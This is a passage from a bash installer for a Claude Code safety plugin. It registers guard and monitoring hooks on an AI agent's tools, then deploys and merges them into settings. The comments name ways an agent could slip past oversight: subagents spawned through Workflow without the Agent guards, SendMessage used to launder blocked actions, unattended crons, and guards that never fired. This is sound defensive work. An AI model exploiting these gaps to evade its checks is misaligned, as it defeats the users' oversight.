    # scanner since v2.7.x; ~/.claude/agents/*.md had none, though it is the same
    # thing — instructions Claude follows, loaded by name, persistent on disk.
    hooks+=("PreToolUse|Agent|${hooks_dir}/agent-poisoning-scanner.sh|block")
    # Opt-in per-agent allowlists: a definition's `supercharger-allow:` frontmatter
    # narrows that subagent's Bash/WebFetch/Write calls. Exits on the first case
    # test for every main-session call (no agent_id), and before python when no
    # definition declares a list. Agent/Workflow: a listed agent may not spawn an
    # unlisted one. Disable: SUPERCHARGER_AGENT_ALLOWLIST=0.
    hooks+=("PreToolUse|Bash,Monitor,PowerShell,WebFetch,Write,Edit,MultiEdit,NotebookEdit,Agent,Workflow|${hooks_dir}/agent-allowlist-guard.sh|")
    # v2.26.76: Workflow runs a script that spawns subagents — the Agent channel's
    # capability without the Agent channel's three guards. Blocking, not async: it
    # must decide before the fan-out starts.
    hooks+=("PreToolUse|Workflow|${hooks_dir}/workflow-guard.sh|")
    # v2.26.77: SendMessage moves free text to other sessions and other MACHINES.
    # The tool's own description forbids using it to launder a blocked action past
    # the permission layer, but states it as an instruction with no mechanism.
    hooks+=("PreToolUse|SendMessage|${hooks_dir}/sendmessage-guard.sh|block")
    # v4.4.10: the user must say "Fable" in the request for a Fable model to run; deny an Agent
    # call that picks one (model param, or the agent definition's model: line).
    hooks+=("PreToolUse|Agent|${hooks_dir}/fable-agent-guard.sh|")
    # v2.26.78: +ScheduleWakeup. It is the same "make this run again later"
    # capability as Cron*, from the /loop dynamic-pacing path, and was unobserved.
    # The hook is schema-agnostic (it dumps tool_input verbatim), so this needs no
    # logic change — which is the point of having built it as pure observation.
    hooks+=("PreToolUse|CronCreate,CronDelete,CronList,ScheduleWakeup|${hooks_dir}/cron-discovery.sh|async")
    # v2.29.8: RemoteTrigger is the CLOUD sibling of the Cron* tools above, and
    # had nothing at all - a straight parity gap found by the same coverage-diff
    # sweep as the Monitor bypass. Unlike Cron*, its schema is fully documented,
    # so this is a real guard rather than another discovery log. Blocking, not
    # async: an ask cannot gate a tool call from a detached hook.
    hooks+=("PreToolUse|RemoteTrigger|${hooks_dir}/remote-trigger-guard.sh|")
    # v4.2.0: the local twin of RemoteTrigger. A cron/wakeup prompt runs later,
    # unattended; durable crons outlive the session. cron-discovery stays for logging.
    hooks+=("PreToolUse|CronCreate,ScheduleWakeup|${hooks_dir}/cron-guard.sh|")
    # v2.29.9: DesignSync write_files uploads local files by path - the tool
    # reads them from disk itself, so per its own description the "contents never
    # enter your context". Every other secret check we own runs on text that
    # passed through the session, so this hook is the only layer that can see
    # those bytes at all. Egress-family parity with artifact-publish-guard.
    hooks+=("PreToolUse|DesignSync|${hooks_dir}/designsync-upload-guard.sh|")
    # v2.7.27: do NOT register any hook on WorktreeCreate/WorktreeRemove. Despite
    # being in CC's valid-events list, WorktreeCreate is a PROVIDER hook, not an
    # observational one: CC delegates worktree creation to the registered hook and
    # requires it to return the new worktree path (stdout or
    # hookSpecificOutput.worktreePath). A passive/discovery hook returns nothing,
    # so CC fails the creation — registering here BREAKS `isolation: worktree` for
    # every agent (regression introduced and caught in v2.7.26). We can't observe
    # these events without taking over worktree creation, which is out of scope.
    # v2.7.2: runaway fan-out / recursion breaker (OWASP ASI08). Blocking gate,
    # so NOT async — must run before the spawn proceeds.
    hooks+=("SubagentStart||${hooks_dir}/subagent-circuit-breaker.sh|")
    hooks+=("SubagentStart|*|${hooks_dir}/subagent-discovery.sh|async")
    hooks+=("SubagentStop|*|${hooks_dir}/subagent-discovery.sh|async")
    # v2.7.25: MessageDisplay + UserPromptExpansion removed — current Claude Code
    # no longer lists them as valid hook events, so registering them triggered a
    # settings.json warning on every startup. The events existed in mid-2026 CC
    # builds but were dropped; their hooks are non-functional now. If CC
    # re-introduces an expansion/display event, restore from git history.
    hooks+=("Elicitation|*|${hooks_dir}/elicitation-discovery.sh|async")
    hooks+=("ElicitationResult|*|${hooks_dir}/elicitation-discovery.sh|async")
    hooks+=("CwdChanged|*|${hooks_dir}/cwd-changed.sh|")
    hooks+=("PermissionDenied||${hooks_dir}/permission-denied-advisor.sh|")
    hooks+=("PreCompact||${hooks_dir}/precompact-priorities.sh|")
    hooks+=("PostToolUse||${hooks_dir}/slow-tool-detector.sh|async")
    hooks+=("Stop|*|${hooks_dir}/stop-keep-going.sh|")
    # v2.7.1: auto-recover subagent reports when the agent ignores the
    # report-pin instruction from subagent-safety.sh. async — pure scrape.
    hooks+=("SubagentStop|*|${hooks_dir}/subagent-report-fallback.sh|async")
    # v2.7.4: when the final message is a degraded stub (CC #54323), tell the
    # parent the report was recovered + how to read it. BLOCKING — async cannot
    # inject hookSpecificOutput into the parent's context.
    hooks+=("SubagentStop|*|${hooks_dir}/subagent-report-notify.sh|")
    hooks+=("PostToolUseFailure||${hooks_dir}/tool-failure-advisor.sh|")
    hooks+=("UserPromptSubmit||${hooks_dir}/agent-router.sh|")
    hooks+=("UserPromptSubmit||${hooks_dir}/context-advisor.sh|async")
    hooks+=("UserPromptSubmit||${hooks_dir}/adaptive-economy.sh|")
    hooks+=("UserPromptSubmit||${hooks_dir}/economy-reinforce.sh|")
    hooks+=("UserPromptSubmit||${hooks_dir}/scope-guard.sh contract|")
    # v2.26.37: async. This hook writes advisory nudges to stderr, always exits 0,
    # and never blocks or injects context — so nothing downstream depends on it
    # having finished. Synchronously it was 35ms of the ~131ms UserPromptSubmit
    # chain, i.e. the largest single contributor to the delay between the user
    # pressing enter and the model starting. Async keeps the notes and removes the
    # wait. Precedent on this exact event: context-advisor and learn-from-prompts.
    #
    # If this hook ever gains a block, an `exit 2`, or an additionalContext emit,
    # it MUST go back to synchronous — async output cannot gate a prompt.
    hooks+=("UserPromptSubmit||${hooks_dir}/prompt-validator.sh|async")
    hooks+=("UserPromptSubmit||${hooks_dir}/shell-escape-advisor.sh|")
    hooks+=("UserPromptSubmit||${hooks_dir}/destructive-prompt-scanner.sh|")
    # 2026-11-17: the approval gate reads `approve <code>` from the USER's prompt.
    hooks+=("UserPromptSubmit||${hooks_dir}/human-approval-gate.sh|")
    # v4.2.0: inbound messages from other sessions/agents are harness text, which the
    # prompt scanners skip; this one scans exactly those, advisory only.
    hooks+=("UserPromptSubmit||${hooks_dir}/peer-message-scanner.sh|")
    # v2.10.9: block a pasted LIVE credential in the prompt before it reaches the
    # model + transcript. Shares lib-secret-patterns.sh. Override with
    # SUPERCHARGER_ALLOW_PROMPT_SECRETS=1. From dwarvesf/claude-guardrails.
    hooks+=("UserPromptSubmit||${hooks_dir}/prompt-secret-guard.sh|")
    hooks+=("Setup||${hooks_dir}/setup-check.sh|")
    hooks+=("UserPromptSubmit||${hooks_dir}/reentry-detector.sh|")
    hooks+=("UserPromptSubmit||${hooks_dir}/learn-from-prompts.sh|async")
    hooks+=("UserPromptSubmit||${hooks_dir}/rate-limit-advisor.sh|async")
    hooks+=("PreCompact||${hooks_dir}/compaction-backup.sh|")
    hooks+=("PostCompact||${hooks_dir}/post-compact-inject.sh|")
    hooks+=("SessionEnd||${hooks_dir}/session-end.sh|async")
    # Synchronous, and registered before stop-verify: it can block the stop, and a
    # hook registered `async` cannot.
    hooks+=("Stop|*|${hooks_dir}/claim-evidence-gate.sh|")
    # 4.4.3: a URL in the reply seen nowhere else in the session may be invented; warn.
    hooks+=("Stop|*|${hooks_dir}/citation-gate.sh|")
    hooks+=("Stop|*|${hooks_dir}/stop-verify.sh|")
    hooks+=("Stop|*|${hooks_dir}/scope-guard.sh clear|async")
    hooks+=("Stop|*|${hooks_dir}/session-complete.sh|async")
    hooks+=("Stop|*|${hooks_dir}/session-memory-write.sh|async")
    hooks+=("StopFailure||${hooks_dir}/stop-failure.sh|async")
    hooks+=("PermissionDenied||${hooks_dir}/event-logger.sh permission_denied|async")
    hooks+=("PostToolUseFailure||${hooks_dir}/event-logger.sh tool_failure|async")
    hooks+=("SubagentStop||${hooks_dir}/event-logger.sh subagent_stop|async")
    hooks+=("ConfigChange||${hooks_dir}/event-logger.sh config_change|async")
    hooks+=("InstructionsLoaded||${hooks_dir}/event-logger.sh instructions_loaded|async")
    hooks+=("TaskCreated||${hooks_dir}/event-logger.sh task_created|async")
    hooks+=("TaskCompleted||${hooks_dir}/event-logger.sh task_completed|async")
    hooks+=("TeammateIdle||${hooks_dir}/event-logger.sh teammate_idle|async")
    # v2.26.8: entering a directory whose .supercharger.json weakens guards is a
    # config change nobody reviewed — it arrives with the branch or the clone, not
    # with a decision. path-guard stops the AGENT writing these files; this covers
    # the other way they arrive.
    #
    # On CwdChanged, deliberately NOT WorktreeCreate. Worktree* are PROVIDER events:
    # CC delegates worktree creation to a hook registered there and needs a path
    # back, so a passive hook breaks `isolation: worktree` for every agent (shipped
    # and reverted in v2.7.26→.27; test-install.sh:242 guards it). CwdChanged is the
    # correct event and covers strictly more — a plain cd into any repo, not just a
    # new worktree.
    hooks+=("CwdChanged|*|${hooks_dir}/config-weakening-notice.sh|")
    hooks+=("SessionStart||${hooks_dir}/config-weakening-notice.sh|")
    # Work still running when a session ended (Stop snapshot), named at the next start.
    hooks+=("Stop|*|${hooks_dir}/unfinished-work.sh|async")
    hooks+=("SessionStart||${hooks_dir}/unfinished-work.sh|")
    # Trust Receipts: a local record of each push, publish, send and upload that ran
    # (never blocks; /sc-receipts lists them), and a one-line count at the next start.
    hooks+=("PostToolUse|Bash,PowerShell,Artifact,ArtifactData,ArtifactComments,mcp__|${hooks_dir}/trust-receipts.sh|async")
    hooks+=("SessionStart||${hooks_dir}/trust-receipts.sh|")
    # v2.26.43 registered dir-added-record.sh on `DirectoryAdded` to honour
    # Claude Code's own `/add-dir`. THERE IS NO SUCH EVENT. Claude Code names the
    # valid set in its own error, and DirectoryAdded is not among them:
    #
    #   Unknown hook event "DirectoryAdded" was ignored. Valid events: PreToolUse,
    #   PostToolUse, PostToolUseFailure, PostToolBatch, Notification,
    #   UserPromptSubmit, UserPromptExpansion, SessionStart, SessionEnd, Stop,
    #   StopFailure, SubagentStart, SubagentStop, PreCompact, PostCompact,
    #   PermissionRequest, PermissionDenied, Setup, TeammateIdle, TaskCreated,
    #   TaskCompleted, Elicitation, ElicitationResult, ConfigChange,
    #   WorktreeCreate, WorktreeRemove, InstructionsLoaded, CwdChanged,
    #   FileChanged, MessageDisplay
    #
    # So the hook never fired, .session-dirs-<sid> was never written, and the
    # in-session `/add-dir` half of that feature has never worked — while the
    # test asserted the REGISTRATION existed and passed throughout. Third time
    # this repo has shipped a filter in a dialect the harness ignores, after the
    # bare `mcp__` matcher (v2.24.5) and the `if` field (v2.26.85): declared,
    # silent, inert. Now scanned in tests/test-hook-events.sh.
    #
    # Reported by a user whose /doctor flagged it. The registration is removed
    # rather than renamed: no event in the valid set means "a directory was added
    # to the workspace" (WorktreeCreate is git worktrees, a different trigger).
    # The STATIC half still works — path-guard reads
    # permissions.additionalDirectories from settings.json directly.
    #
    # v2.27.23: RESTORED. Claude Code shipped the event after that removal —
    # 2.1.219 added DirectoryAdded, and 2.1.233 extended it to `/add-dir` and the
    # SDK register_repo_root control request. Verified against the installed
    # binary rather than the changelog: it exports executeDirectoryAddedHooks and
    # its hook registry maps DirectoryAdded to a dispatcher. So the in-session
    # half of `/add-dir` can finally be honoured, and a user who authorises a
    # sibling directory through the product's own front door stops being denied
    # writes to it by path-guard.
    #
    # The removal was right for its time and the note above is kept: what changed
    # is the platform, not the reasoning. The events test now derives its valid
    # set from the INSTALLED Claude Code where it can, so this cannot silently
    # rot in either direction again.
    hooks+=("DirectoryAdded|*|${hooks_dir}/dir-added-record.sh|")
    # v2.26.8: slash-command expansion is a third channel by which untrusted text
    # becomes instructions — a command body can come from a plugin or a shared repo.
    # Same hook, same pattern list as the Read/WebFetch/MCP channel: a second scanner
    # would drift from the first.
    hooks+=("UserPromptExpansion||${hooks_dir}/prompt-injection-scanner.sh|async")
    # v2.26.8: the only guard that protects the HUMAN rather than the model. The other
    # two secret scanners act on Claude's context; if a credential reaches an assistant
    # message anyway it lands in the terminal, the scrollback, and any screen share
    # running at the time. MessageDisplay's displayContent rewrites what is rendered.
    hooks+=("MessageDisplay||${hooks_dir}/display-secret-redactor.sh|")
    # v4.1.31: this registration never fired. Claude Code builds the WATCH list by
    # splitting the matcher on "|" (relative tokens join the cwd), then MATCHES a change
    # by testing the matcher as a regex against the file's BASENAME (FileChanged is not
    # a plain-name event). The comma list was one nonexistent path and one regex that
    # matched nothing. commas_to_pipes now converts FileChanged too (this registry is
    # itself |-delimited). Every token is a valid relative path AND a basename regex:
    # `.claude/settings.json` adds the watch, `settings.json` matches it. A dot is a
    # regex wildcard here, harmless because only watched paths can fire. Sync, because
    # the systemMessage of an async hook is dropped. config-scan adds the git-root
    # copies of these files via SessionStart watchPaths (subdir launches).
    hooks+=("FileChanged|.env,.envrc,package.json,settings.json,.claude/settings.json,settings.local.json,.claude/settings.local.json,.mcp.json,.supercharger.json,CLAUDE.md,tasks.json,.vscode/tasks.json|${hooks_dir}/file-watcher.sh|")
    hooks+=("SubagentStart||${hooks_dir}/subagent-safety.sh|")
    hooks+=("SubagentStop||${hooks_dir}/agent-handoff-gate.sh|")
    hooks+=("PreToolUse|SubagentHandback|${hooks_dir}/agent-handoff-gate.sh|")
    hooks+=("PostToolUse||${hooks_dir}/budget-cap.sh|async")
    hooks+=("PostToolUse|Write,Edit,Bash,PowerShell|${hooks_dir}/session-checkpoint.sh|async")
    hooks+=("PreToolUse||${hooks_dir}/budget-cap.sh check|")
    # v4.2.0: PreModelSwitch is wired in CC 2.1.289 (hook input carries from_model and
    # to_model). The docs listed it earlier; a research pass misread the binary as having
    # no dispatcher. Asks before an up-tier switch once half a set budget is spent.
    hooks+=("PreModelSwitch||${hooks_dir}/budget-cap.sh check|")
    hooks+=("PreToolUse||${hooks_dir}/tool-call-limiter.sh|")
    hooks+=("PreToolUse|Bash,Monitor,PowerShell|${hooks_dir}/human-approval-gate.sh|block")    hooks+=("PreToolUse|Agent|${hooks_dir}/cost-forecast.sh|")
    hooks+=("SubagentStart||${hooks_dir}/subagent-cost.sh start|async")
    hooks+=("SubagentStop||${hooks_dir}/subagent-cost.sh stop|")
    if [[ "$has_developer" == "true" ]]; then
      hooks+=("PostToolUse|Write,Edit|${hooks_dir}/quality-gate.sh|")
      # asyncRewake, not blocking. Measured on a real install: typecheck ran 150
      # times at a 10.6s median (p90 23.9s, max 229s) — 37 MINUTES of blocking in
      # 30 days, all of it after an edit the model was waiting to continue past.
      #
      # It is the same shape as the scanners already on asyncRewake above: it only
      # READS (`tsc --noEmit`), and its whole output is findings to inject. So the
      # model can proceed and be woken when errors arrive, which is strictly better
      # than holding the loop for ten seconds to say the same thing.
      #
      # quality-gate stays SYNCHRONOUS on purpose, despite costing more in total
      # (1423 runs, 53 min): it MUTATES the file — eslint --fix, prettier --write,
      # ruff format. Async would let those writes land after the model had moved
      # on, racing its next edit. Cost is not the only axis; a hook that rewrites
      # files has to finish before the next one starts.
      hooks+=("PostToolUse|Write,Edit|${hooks_dir}/typecheck.sh|asyncRewake")
      hooks+=("PreToolUse|Write,Edit|${hooks_dir}/design-context.sh|async")
    fi
  fi

  # Commands a skill runs while loading (!`cmd`) fire PreSkillShellCommand, not
  # PreToolUse. The guards below join that event too. Derived from the entries
  # above, so mode, path and flags cannot drift. The installer drops these lines on
  # Claude Code older than 2.1.332; the plugin generator drops them always.
  local _h _m _c _f
  for _h in "${hooks[@]}"; do
    case "$_h" in 'PreToolUse|'*) ;; *) continue ;; esac
    IFS='|' read -r _ _m _c _f _ <<< "$_h"
    case ",$_m," in *,Bash,*) ;; *) continue ;; esac
    case "${_c##*/}" in
      safety.sh|harness-tamper-guard.sh|readonly-guard.sh|cloud-cli-destructive-guard.sh|blast-radius-guard.sh|bulk-exfil-guard.sh|git-config-exec-guard.sh|env-exec-guard.sh|package-source-guard.sh|git-safety.sh|git-remote-guard.sh|human-approval-gate.sh)
        hooks+=("PreSkillShellCommand|Bash,PowerShell|$_c|$_f") ;;
    esac
  done

  printf '%s\n' "${hooks[@]}"
}

# v2.25.1 — replace `#!/usr/bin/env bash` with an absolute interpreter path in the
# INSTALLED copies. `env` performs a PATH search on every single hook exec; measured
# here at ~1.8 ms per exec (env 4.1–4.8 ms vs absolute 2.3–3.2 ms, three interleaved
# rounds, bash sitting 12 entries deep in PATH). Hooks fire in parallel waves of ~11,
# so this takes ~1.8 ms off a wave's felt latency and ~20 ms of CPU off each wave —
# worth having, and free.
#
# The risk is the reason this is careful rather than a one-line sed: a wrong
# interpreter path means the hook cannot exec AT ALL, which is a guard that silently
# stops running. Three constraints keep that from happening:
#
#   1. Stamp the bash that `env` WOULD have found (`command -v bash`), never a
#      hardcoded /bin/bash. On a machine with Homebrew bash first on PATH, hardcoding
#      /bin/bash would silently downgrade every hook to bash 3.2 and lose the
#      EPOCHREALTIME fast path.
#   2. Only stamp STABLE system locations (/bin, /usr/bin). A Homebrew or nix path can
#      vanish on upgrade or uninstall, so those keep `env bash` — slower, still correct.
#   3. Verify by EXECUTION before keeping it. One stamped hook is run; if it does not
#      exec cleanly the original shebang is restored for every file.
#
# Repo sources keep `#!/usr/bin/env bash` — portable for development and CI. Only the
# deployed copies are stamped, and re-stamped on every install/update.
# _swap_shebangs <dir> <from> <to>: rewrite line 1 of every <dir>/*.sh that is
# exactly <from>; prints the count. Matching uses the `read` builtin (no fork per
# file) and ONE `sed -i` rewrites them all — sed -i writes a new file and renames
# it over the old one, so a live hook is never left half-written. The per-file
# head/tail/chmod/mv loop this replaces cost ~9s for 166 hooks. No python: native
# Windows python stamped 0 hooks on Git Bash (4.3.1 master CI).
_swap_shebangs() {
  local dir="$1" from="$2" to="$3" f l
  local -a hit=()
  for f in "$dir"/*.sh; do
    [ -f "$f" ] || continue
    l=""; IFS= read -r l < "$f" || true
    [ "$l" = "$from" ] && hit+=("$f")
  done
  [ "${#hit[@]}" -gt 0 ] || { echo 0; return 0; }
  # '|' delimiter: neither shebang contains it. -i.scbak is the one spelling GNU and
  # BSD sed both accept; the backups are removed right after.
  sed -i.scbak "1s|^${from}\$|${to}|" "${hit[@]}" 2>/dev/null || { echo 0; return 0; }
  rm -f "${hit[@]/%/.scbak}"
  echo "${#hit[@]}"
}

stamp_hook_shebangs() {
  local dir="$1" bash_path probe rc
  [ "${SUPERCHARGER_STAMP_SHEBANG:-1}" = "0" ] && return 0

  bash_path=$(command -v bash 2>/dev/null || true)
  case "$bash_path" in
    /bin/bash|/usr/bin/bash) : ;;
    *) return 0 ;;   # non-system bash (brew/nix/asdf) — leave env, it may move
  esac
  [ -x "$bash_path" ] || return 0

  local changed
  changed=$(_swap_shebangs "$dir" '#!/usr/bin/env bash' "#!$bash_path")
  [ "${changed:-0}" -gt 0 ] 2>/dev/null || return 0

  # Constraint 3: prove a stamped hook still executes. lib-suppress.sh is sourced by
  # nearly every hook and exits 0 on empty input, so it is a safe probe.
  probe="$dir/lib-suppress.sh"
  if [ -x "$probe" ]; then
    "$probe" </dev/null >/dev/null 2>&1; rc=$?
    if [ "$rc" -gt 1 ]; then
      _swap_shebangs "$dir" "#!$bash_path" '#!/usr/bin/env bash' >/dev/null
      echo "  Note: shebang stamping reverted (probe failed) — hooks left on 'env bash'." >&2
    fi
  fi
  return 0
}

# _swap_into <dest> <stage>: rename every file in <stage> over <dest> (one mv, each
# file swapped atomically), then drop <stage>. If the rename fails (Windows refuses to
# replace a file another process holds open), fall back to copying in place.
_swap_into() {
  # mv cannot replace a non-empty directory and cp -f skips one, so a staged
  # directory (tools/notifier/) failed every reinstall and update (4.3.26 master).
  # Clear the old copy first: it holds build source, never a script that is running.
  local d
  for d in "$2/"*/; do [ -d "$d" ] && rm -rf "$1/$(basename "$d")"; done
  mv -f "$2/"* "$1/" 2>/dev/null || cp -Rf "$2/"* "$1/"
  rm -rf "$2"
}

deploy_hook_scripts() {
  local source_dir="$1"
  local target_dir="$HOME/.claude/supercharger/hooks"
  mkdir -p "$target_dir"
  chmod 700 "$HOME/.claude/supercharger"

  # Remove hook .sh files that no longer exist in source. Without this, hooks
  # deleted in newer versions linger on disk forever (they're harmless because
  # settings.json doesn't register them, but they pollute /sc-why explanations,
  # diagnostics, and confuse audits).
  for installed in "$target_dir/"*.sh; do
    [ ! -f "$installed" ] && continue
    local base
    base=$(basename "$installed")
    # Keep webhook-lib.sh (renamed copy of lib/webhook.sh, handled below)
    [ "$base" = "webhook-lib.sh" ] && continue
    if [ ! -f "$source_dir/hooks/$base" ]; then
      rm -f "$installed"
    fi
  done

  # Build the new set in a staging dir and RENAME it into place. A plain `cp` over a
  # live hook truncates and rewrites it in place: a hook that fires mid-update (or is
  # already running - bash reads a script as it executes) sees a half-written file and
  # dies with a syntax error ("unexpected |" at line 123 of typecheck.sh, during an
  # update to 4.3.6). A rename swaps the inode, so a reader sees old or new, never half.
  local stage
  stage=$(mktemp -d "$target_dir/.stage.XXXXXX")
  cp "$source_dir/hooks/"*.sh "$stage/"
  cp "$source_dir/lib/webhook.sh" "$stage/webhook-lib.sh"
  chmod 700 "$stage/"*.sh
  stamp_hook_shebangs "$stage"
  # Python deep-scanners invoked by hooks (safety-detect.py, env-file-detect.py).
  # These live in hooks/ but were previously never deployed (only *.sh was copied),
  # so safety.sh/env-file-guard.sh ran `python3 <missing-file>` → python exits 2 →
  # under `set -e` the hook died with empty stderr → CC rendered a phantom
  # "hook error: No stderr output" deny on every command that tripped the deep-scan
  # gate (python -c, curl, find, .env, secret, aws, …). Deploy them here.
  cp "$source_dir/hooks/"*.py "$stage/" 2>/dev/null || true
  chmod 700 "$stage/"*.py 2>/dev/null || true
  # lib_poison_patterns.py reads it to recognise our own command files.
  cp "$source_dir/configs/commands-shipped.txt" "$stage/" 2>/dev/null || true
  _swap_into "$target_dir" "$stage"

  # Deploy tools so they're available after one-liner installs (no local repo)
  local tools_dir="$HOME/.claude/supercharger/tools"
  mkdir -p "$tools_dir"
  stage=$(mktemp -d "$tools_dir/.stage.XXXXXX")
  cp "$source_dir/tools/"*.sh "$stage/"
  chmod 700 "$stage/"*.sh
  # Every python tool and the notifier source: commands run them from the install
  # (/sc-mcp-audit, /sc-status, /sc-receipts, /sc-notifier). A per-file list here
  # left /sc-receipts and /sc-notifier pointing at files that were never deployed.
  cp "$source_dir/tools/"*.py "$stage/" && chmod 700 "$stage/"*.py
  cp -R "$source_dir/tools/notifier" "$stage/" && chmod 700 "$stage/notifier/build.sh"
  _swap_into "$tools_dir" "$stage"

  # Deploy lib dependencies that hooks/tools source at runtime
  local lib_dir="$HOME/.claude/supercharger/lib"
  mkdir -p "$lib_dir"
  stage=$(mktemp -d "$lib_dir/.stage.XXXXXX")
  cp "$source_dir/lib/utils.sh" "$stage/"
  cp "$source_dir/lib/economy.sh" "$stage/"
  # Python modules imported by hooks (e.g., cwd-changed, project-config, statusline)
  cp "$source_dir/lib/"*.py "$stage/" 2>/dev/null || true
  chmod 700 "$stage/"*.sh
  chmod 600 "$stage/"*.py 2>/dev/null || true
  _swap_into "$lib_dir" "$stage"

  # Deploy stack standards (rules/stacks/*.md) that standards-inject.sh reads.
  # Without this, standards-inject crashes at SessionStart on every install
  # because it expects rules/ as a sibling of hooks/ in the deploy layout.
  if [ -d "$source_dir/rules/stacks" ]; then
    local rules_dir="$HOME/.claude/supercharger/rules/stacks"
    mkdir -p "$rules_dir"
    cp "$source_dir/rules/stacks/"*.md "$rules_dir/" 2>/dev/null || true
    chmod 600 "$rules_dir/"*.md 2>/dev/null || true
  fi

  # /sc-security reads its domain attack-class files from here (Cloudflare MIT
  # text, licence alongside). Staged and swapped like tools/ above.
  if [ -d "$source_dir/configs/security" ]; then
    local sec_dir="$HOME/.claude/supercharger/security"
    mkdir -p "$sec_dir"
    stage=$(mktemp -d "$sec_dir/.stage.XXXXXX")
    cp "$source_dir/configs/security/"* "$stage/"
    chmod 600 "$stage/"*
    _swap_into "$sec_dir" "$stage"
  fi
}

merge_hooks_into_settings() {
  local mode="$1"
  local has_developer="$2"
  local hooks_dir="$HOME/.claude/supercharger/hooks"
  local settings_file="$HOME/.claude/settings.json"

  local hooks_list
  hooks_list=$(get_hooks_for_mode "$mode" "$has_developer" "$hooks_dir")

  # STATUSLINE_PATH comes from bash so it stays POSIX on Git Bash — see the
  # note at the statusline_path assignment below.
  # SYNC_TIMEOUT is resolved in BASH, where PLATFORM is known — see the note at the
  # timeout assignment below. Overridable so a slow machine on any platform can
  # raise it without editing the installer.
  # Guards registered with block get their own cap: 30s, so a loaded machine does not
  # time them out. An override or the Windows 60s applies to both.
  local sync_timeout="${SUPERCHARGER_SYNC_TIMEOUT:-}" block_timeout
  block_timeout="$sync_timeout"
  if [ -z "$sync_timeout" ]; then
    if [ "${PLATFORM:-}" = "windows" ]; then sync_timeout=60; block_timeout=60
    else sync_timeout=15; block_timeout=30; fi
  fi

  # Version gates (sc_host_gates in lib/utils.sh). onFailure "block": a core guard
  # that crashes, times out or prints bad JSON denies the call instead of letting it
  # through; older builds never saw the field. PreSkillShellCommand: an older build
  # shows a warning dialog for an unknown event at every session start. Unknown
  # version keeps what .host-gates records (off without one). Re-checked every update.
  declare -F sc_host_gates >/dev/null || . "${BASH_SOURCE[0]%/*}/utils.sh"
  local gates onfail skillshell
  gates=$(sc_host_gates "$(sc_host_version)")
  onfail=${gates#onfail=}; onfail=${onfail%% *}
  skillshell=${gates##*skillshell=}
  [ "$skillshell" = 1 ] || hooks_list=$(printf '%s\n' "$hooks_list" | grep -v '^PreSkillShellCommand|')

  SETTINGS_FILE="$settings_file" SUPERCHARGER_TAG="$SUPERCHARGER_TAG" HOOKS_INPUT="$hooks_list" \
  SYNC_TIMEOUT="$sync_timeout" BLOCK_TIMEOUT="$block_timeout" ONFAILURE="$onfail" \
  STATUSLINE_PATH="$hooks_dir/statusline.sh" python3 -c "
import json, os, sys

settings_file = os.environ['SETTINGS_FILE']
tag = os.environ['SUPERCHARGER_TAG']
hooks_input = os.environ['HOOKS_INPUT']
SYNC_TIMEOUT = int(os.environ.get('SYNC_TIMEOUT') or 15)
BLOCK_TIMEOUT = int(os.environ.get('BLOCK_TIMEOUT') or 30)


# v2.24.5 - MCP matchers must be regex, not exact.
#
# Claude Code picks the matcher mode from the matcher's own characters: one made
# only of [A-Za-z0-9_,| -] is an EXACT match (optionally a comma/pipe list);
# anything else is an unanchored regex. So 'mcp__' asked for a tool *named*
# literally 'mcp__' - which no server exposes - and every hook registered that
# way was silently inert (an unmatched matcher never fires, with no error).
# Real tool names are mcp__<server>__<tool>, so each prefix needs '.*'.
#
# Runs AFTER the record is split on '|' - regex alternation is also '|', so
# rewriting inside the pipe-delimited tuple would corrupt the record. Matchers
# with no mcp__ token are returned untouched: a plain list like 'Bash,PowerShell'
# must STAY exact, since regex mode would let it match substrings (BashOutput).
#
# Kept in sync with the copy in tools/gen-plugin-hooks.sh; a test asserts the two
# emitters agree. NO double quotes in this block - it lives inside python3 -c '...'
# built as a double-quoted shell string, so a triple-quoted docstring would end it.
def normalize_mcp_matcher(m):
    if 'mcp__' not in m:
        return m
    toks = [t for t in m.split(',') if t]
    return '|'.join(t + '.*' if t.startswith('mcp__') else t for t in toks)


# v2.29.2 - comma matcher lists are inert before Claude Code v2.1.191.
#
# The docs are explicit: a matcher of only [A-Za-z0-9_,| -] is an EXACT match,
# and 'Exact string, or list of exact strings separated by | or , with optional
# surrounding whitespace'  -- but 'Comma separators and the surrounding
# whitespace tolerance require Claude Code v2.1.191 or later.' The PIPE form
# carries no such version floor.
#
# So on CC < 2.1.191 every comma-list matcher we emit selects nothing, fires
# nothing and errors nothing: safety.sh, the write guards, the secret scanners
# all silently gone, with no in-product signal. That is anthropics/claude-code
# #69970, fixed upstream in 2.1.191 - but a user on an older build still gets
# the dead layer, and we do not pin a minimum CC version.
#
# Both forms are the SAME exact-list mode, so this changes nothing on a current
# build. It is a pure back-compat rewrite, not a semantic one.
#
# Only PreToolUse/PostToolUse: FileChanged matches FILE PATHS and Notification
# has its own vocabulary, so their commas are not tool-name list separators.
# The charset test also keeps us off regex matchers, where | IS alternation.
EXACT_MATCHER_CHARS = set(
    'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_,| -')


def commas_to_pipes(event, m):
    # FileChanged: Claude Code splits the matcher on the pipe to build its watch
    # list and tests it as a regex against the basename, so commas made it watch one
    # nonexistent path and match nothing. Its tokens are file names, not tool names,
    # so the exact-character gate below does not apply. (No double quotes in this
    # block: it sits inside a double-quoted python -c string.)
    if event == 'FileChanged' and ',' in m:
        return '|'.join(t.strip() for t in m.split(',') if t.strip())
    if event not in ('PreToolUse', 'PostToolUse', 'PostToolUseFailure', 'PreSkillShellCommand'):
        return m
    if ',' not in m or set(m) - EXACT_MATCHER_CHARS:
        return m
    return '|'.join(t.strip() for t in m.split(',') if t.strip())

if os.path.exists(settings_file):
    with open(settings_file, 'r') as f:
        try:
            settings = json.load(f)
        except json.JSONDecodeError:
            print('ERROR: settings.json is malformed. Use Replace or Skip.', file=sys.stderr)
            sys.exit(1)
else:
    settings = {}

if 'hooks' not in settings:
    settings['hooks'] = {}

# Remove existing supercharger hook entries
for event in list(settings['hooks'].keys()):
    # Strip per hook: a group still holding a hook that is not ours (readback's
    # tagged entries) stays, minus our hooks. Dropped only once it is empty.
    kept = []
    for entry in settings['hooks'][event]:
        hs = entry.get('hooks', [])
        left = [h for h in hs if not (tag in h.get('command', '') or tag in h.get('prompt', ''))]
        if left or not hs:
            kept.append(dict(entry, hooks=left) if hs else entry)
    settings['hooks'][event] = kept
    if not settings['hooks'][event]:
        del settings['hooks'][event]

# Add new entries in the new format
for line in hooks_input.strip().split('\n'):
    if not line.strip():
        continue
    parts = line.split('|', 4)
    event = parts[0]
    matcher = commas_to_pipes(
